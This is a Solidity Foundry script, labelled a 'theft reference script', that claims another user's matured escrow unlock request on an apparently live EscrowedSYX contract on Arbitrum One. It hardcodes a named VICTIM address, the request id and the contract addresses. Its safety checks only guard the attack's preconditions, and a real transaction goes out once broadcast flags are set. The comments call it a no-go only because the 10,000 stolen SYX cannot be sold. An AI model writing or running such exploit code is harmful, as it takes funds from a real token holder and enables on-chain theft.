// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-176 SynthEx EscrowedSYX claimUnlocked theft reference script (Arbitrum One, chain id 42161).
// NO-GO economically: 10,000 SYX has no observable DEX/OTC exit -> realizable value $0.
// This script is complete and guarded for reproducibility and review.
// Reads PRIVATE_KEY from env (never stored in files). Dry-run is default in run.sh;
// broadcasting requires --broadcast AND CONFIRM_BROADCAST=YES.

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IEscrowedSYX {
    function claimUnlocked(bytes32[] calldata requestIds) external;
    function unlocked(bytes32 requestId) external view returns (uint256);
    function paused() external view returns (bool);
    function lockPeriod() external view returns (uint256);
    function unlockRequests(bytes32 requestId) external view returns (uint256 amount, uint256 claimed, uint256 requestTime);
    function getRequestId(address user, uint256 index) external pure returns (bytes32);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

contract ClaimUnlockedScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant ESSYX = 0xd4b3e086ad2132aCFd51b692ee3c58DA84218888;
    address constant ESSYX_IMPL = 0x2f3a10b141b0a036Ff5c93220a46Be0B7cDa887F;
    address constant SYX = 0x18Fa738852eDa3FE309459c97782c44aFa5C199b;
    address constant VICTIM = 0x25d5c669c18C13CD09ee4576E1B5D2f35fE5d2c7;
    bytes32 constant REQ = 0xfc2b6bc93d57f826632c4b23b260873b3a01c12dae7b2fd93b1f5e7de03d05f4;
    uint256 constant EXPECTED_AMOUNT = 10_000e18;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        require(block.chainid == 42161, "wrong chain id: expected 42161");
        require(ESSYX.code.length == 680, "proxy code length changed");
        require(ESSYX_IMPL.code.length == 22002, "impl code length changed");
        require(SYX.code.length == 680, "SYX code length changed");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        bool dry = vm.envOr("DRY_RUN", uint256(0)) == 1;
        if (dry) {
            // dry-run only: local simulation as sender; never broadcast.
            vm.deal(sender, 1 ether);
        }

        IEscrowedSYX es = IEscrowedSYX(ESSYX);
        require(!es.paused(), "EscrowedSYX is paused");
        require(es.getRequestId(VICTIM, 0) == REQ, "requestId mismatch");
        (uint256 amount, uint256 claimed, uint256 requestTime) = es.unlockRequests(REQ);
        require(amount == EXPECTED_AMOUNT, "request amount changed");
        require(claimed == 0, "request already claimed");
        require(block.timestamp >= requestTime + es.lockPeriod(), "request not mature");
        uint256 claimable = es.unlocked(REQ);
        require(claimable > 0 && claimable <= EXPECTED_AMOUNT, "nothing claimable");
        require(IERC20(SYX).balanceOf(ESSYX) >= claimable, "escrow SYX balance insufficient");
        require(IERC20(SYX).totalSupply() == 10_000_000e18, "SYX supply changed");

        emit log_named_address("sender", sender);
        emit log_named_address("escrowedSYX", ESSYX);
        emit log_named_address("SYX", SYX);
        emit log_named_uint("claimable_syx_wei", claimable);
        emit log_named_uint("syx_total_supply_wei", IERC20(SYX).totalSupply());

        bytes32[] memory ids = new bytes32[](1);
        ids[0] = REQ;

        if (dry) {
            vm.prank(sender);
            es.claimUnlocked(ids);
        } else {
            vm.startBroadcast(pk);
            es.claimUnlocked(ids);
            vm.stopBroadcast();
        }

        emit log_named_uint("sender_syx_after_wei", IERC20(SYX).balanceOf(sender));
        emit log_named_uint("escrow_syx_after_wei", IERC20(SYX).balanceOf(ESSYX));
        emit log_named_uint("unlocked_after_wei", es.unlocked(REQ));
    }
}
